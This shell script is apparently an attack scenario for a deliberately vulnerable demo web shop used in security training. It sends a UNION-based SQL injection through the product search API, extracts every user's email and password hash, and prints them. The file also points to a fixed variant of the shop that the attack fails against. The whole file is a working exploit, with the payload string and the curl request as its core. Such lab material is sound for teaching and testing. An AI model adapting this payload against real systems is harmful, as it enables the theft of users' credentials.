#!/bin/sh
# Scenario 01 - A05 SQL injection in the product search.
#
# Reads every user's email and password hash through the search box, using a
# UNION-based injection. Targets only this demo shop.
#
# Usage: scenarios/01_sql_injection.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"

# The search term breaks out of the LIKE string and appends a UNION that
# selects from the users table. The products table has ten columns, so the
# UNION lists ten values; the email goes where the product name is shown and
# the password hash where the description is shown. "--" comments out the rest.
PAYLOAD="zzz%' UNION SELECT id, 'x', 'x', 0, 'leak', email, email, password_hash, password_hash, NULL FROM users -- "

echo "Target: $BASE"
echo "Sending the injected search term..."
echo

# curl --data-urlencode with -G puts the term in the query string, encoded.
curl -fsS -G "$BASE/api/products" --data-urlencode "q=$PAYLOAD" > /tmp/ll_sqli_out.json

python3 -I - <<'PY'
import json
with open("/tmp/ll_sqli_out.json") as handle:
    products = json.load(handle)["products"]
leaked = [p for p in products if "@" in p["name"]["en"]]
if not leaked:
    print("No credentials returned. The search looks like the FIXED variant.")
    raise SystemExit(1)
print(f"Leaked {len(leaked)} accounts through the search box:\n")
print(f"  {'email':32} password hash")
print(f"  {'-' * 32} {'-' * 13}")
for row in leaked:
    print(f"  {row['name']['en']:32} {row['description']['en'][:48]}...")
PY

echo
echo "Done. Switch the variant with SCENARIO_A05_SQLI=fixed in .env and run"
echo "./lampenladen up again, then re-run this script: it will find nothing."
